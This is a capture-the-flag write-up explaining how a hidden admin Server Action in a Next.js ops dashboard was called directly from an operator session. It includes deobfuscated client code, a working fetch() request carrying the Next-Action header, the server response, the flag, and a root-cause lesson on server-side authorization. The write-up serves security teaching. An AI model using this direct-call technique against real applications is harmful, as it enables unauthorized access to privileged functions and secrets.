# Need To Know — Web (250)

**Author:** devjr
**Flag:** `bypass{f1c7d2bb1aa2a930fc7bf031}`

> A regional ops dashboard that a few teams use to keep tabs on fleet status day to day. The page
> itself is tidy — a couple of stat tiles, nothing more. But browsers these days are handed a lot
> more than what actually gets drawn on screen, and not everyone who built this remembered that.
>
> Somewhere in what your browser already downloaded is a function this dashboard would rather you
> not call yourself.

## TL;DR

The dashboard hides an "admin-only" panel with a client-side `role === "admin"` check. The admin
action behind it is a Next.js **Server Action** whose ID is shipped to every browser, and the
server never re-checks the role. Calling that action directly as a plain `operator` returns the
master key, which is the flag.

## Recon

The target is served over HTTPS at `https://16.178.198.97:8445/` (it 400s on plain HTTP — "The
plain HTTP request was sent to HTTPS port"). The landing page is a "Northfall Ops" login screen
with demo operator credentials pre-filled (`ops_demo`). Signing in lands on `/dashboard`, which
shows three tiles — Active Vehicles, On-Time %, Open Incidents — and nothing else.

It's a Next.js (App Router) app. The page renders server-side, but Next still ships the page
component to the browser as a client chunk. After login the browser pulls:

```
/_next/static/chunks/app/dashboard/page-072a1462d7823250.js   (~4 KB)
```

## The downloaded code

Deobfuscated, the relevant parts of the dashboard chunk:

```js
var r = s(2119);
var l = (0, r.$)("607f7769e56d192f55e330682d03024a29b94c9d"); // rotateMasterKey
var i = (0, r.$)("7fb44debca576332c92361f2f1de62b7a91422f1"); // getStats
var c = (0, r.$)("83b3e16a42b36bd72d5c05c2b29946080843c8f9"); // maintenanceQueue
    (0, r.$)("1a1447b3c9cb14ab92595ef4126da3cda3bcd839");      // whoami
    (0, r.$)("a5b8c1700254906b8b9f3e720dd2717f4fdb6f17");
var o = (0, r.$)("0432e71d89b082111f62fdd3f6956abbadbbf9e3"); // logout

// Admin Tools panel
function d() {
  async function s() {                 // onClick for "Rotate Telematics Master Key"
    let e = await l();
    t(prev => [...prev, `rotateMasterKey -> ${e.status}: ${e.masterKey}`]);
  }
  async function r() { ... await c(); ... }   // "View Maintenance Queue"
  return <div> ... "Admin Tools" ... </div>;
}

function u(e) {                        // the dashboard page component
  let { username: l, role: c } = e;
  ...
  "admin" === c && <d />;              // panel only rendered for admins
}
```

`(0, r.$)(...)` is `createServerReference(id)` — it turns a hash into a callable **Server Action**.
Two things matter:

1. The **Rotate Telematics Master Key** button (which calls action `607f7769…` and prints a
   `masterKey`) lives inside `d()`, and `d()` is only mounted when `role === "admin"`.
2. We log in as `operator`, so the panel never renders — but the action ID `607f7769…` is still
   baked into the JavaScript that **every** user downloads.

That's the "need to know": the button is hidden from me, but the function behind it was handed to
my browser anyway. Hiding UI is not authorization.

## Exploitation

Next.js invokes a Server Action by POSTing to the current route with a `Next-Action: <actionId>`
header and a JSON array of arguments as the body. The server resolves the action purely from that
header — it does **not** re-verify that the caller is an admin.

From the authenticated operator session, call the admin action directly (browser console):

```js
const res = await fetch('/dashboard', {
  method: 'POST',
  headers: {
    'Accept': 'text/x-component',
    'Next-Action': '607f7769e56d192f55e330682d03024a29b94c9d', // rotateMasterKey
    'Content-Type': 'text/plain;charset=UTF-8',
  },
  body: '[]',
  credentials: 'same-origin',
});
console.log(await res.text());
```

Response:

```
0:["$@1",["oOye6vrSvmZnBhtMnkuWB",null]]
1:{"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}
```

For completeness, the other references resolve to: `getStats` (the three tiles),
`maintenanceQueue` (vehicle list), a `whoami` returning
`{"username":"ops_demo","role":"operator"}`, and logout. Only `rotateMasterKey` was gated behind
the client-side admin check.

## Flag

```
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Root cause / takeaway

The server action performs a privileged operation but trusts the client to decide who may call it
— the authorization check (`role === "admin"`) exists only in React render logic, not on the
server. Because Server Action IDs are public and the dispatch endpoint is reachable by any
authenticated user, the hidden admin function was callable by a plain operator.

**Authorization must be enforced server-side inside the action itself**, not by whether the UI
chooses to draw the button.

## Files in this folder

- `WRITEUP.md` — this writeup
- `solve.js`   — browser-console solver; calls every server action and prints the flag
- `solve.sh`   — standalone curl solver (logs in, then calls the admin action)
